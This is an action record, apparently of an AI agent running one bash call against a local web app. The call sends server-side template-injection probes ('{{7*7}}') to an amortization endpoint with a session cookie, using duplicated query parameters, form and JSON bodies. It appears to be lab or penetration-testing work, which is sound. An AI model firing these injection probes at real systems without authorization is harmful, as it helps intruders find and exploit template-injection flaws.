# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"C='session=eyJ1c2VyX2lkIjoxfQ.aw46kw.TU9a2N1LyWBODcM_IBJdw-bqvy4'\nB='http://127.0.0.1:32932'\necho '=== duplicate term ==='\ncurl -s -o /tmp/d1.txt -w 'code=%{http_code} size=%{size_download}\\n' -G \"$B/amortization\" --data-urlencode 'term=3' --data-urlencode 'term={{7*7}}' -H \"Cookie: $C\"\ngrep -c '\u003ctd\u003e' /tmp/d1.txt\necho '=== reversed duplicate ==='\ncurl -s -o /tmp/d2.txt -w 'code=%{http_code} size=%{size_download}\\n' -G \"$B/amortization\" --data-urlencode 'term={{7*7}}' --data-urlencode 'term=3' -H \"Cookie: $C\"\necho '=== POST form ==='\ncurl -s -o /tmp/d3.txt -w 'code=%{http_code} size=%{size_download}\\n' -X POST \"$B/amortization\" --data 'term={{7*7}}' -H \"Cookie: $C\"\nhead -c 200 /tmp/d3.txt; echo\ncurl -s -o /tmp/d4.txt -w 'code=%{http_code} size=%{size_download}\\n' -X POST \"$B/amortization\" --data 'term=3' -H \"Cookie: $C\"\ngrep -c '\u003ctr\u003e' /tmp/d4.txt\necho '=== POST JSON ==='\ncurl -s -o /tmp/d5.txt -w 'code=%{http_code} size=%{size_download}\\n' -X POST \"$B/amortization\" -H 'Content-Type: application/json' -H \"Cookie: $C\" --data '{\"term\":\"{{7*7}}\"}'\nhead -c 300 /tmp/d5.txt; echo\ncurl -s -o /tmp/d6.txt -w 'code=%{http_code} size=%{size_download}\\n' -X POST \"$B/amortization\" -H 'Content-Type: application/json' -H \"Cookie: $C\" --data '{\"term\":\"3\"}'\ngrep -c '\u003ctr\u003e' /tmp/d6.txt","timeout":60},"identifier":"test_param_smuggling"}
```

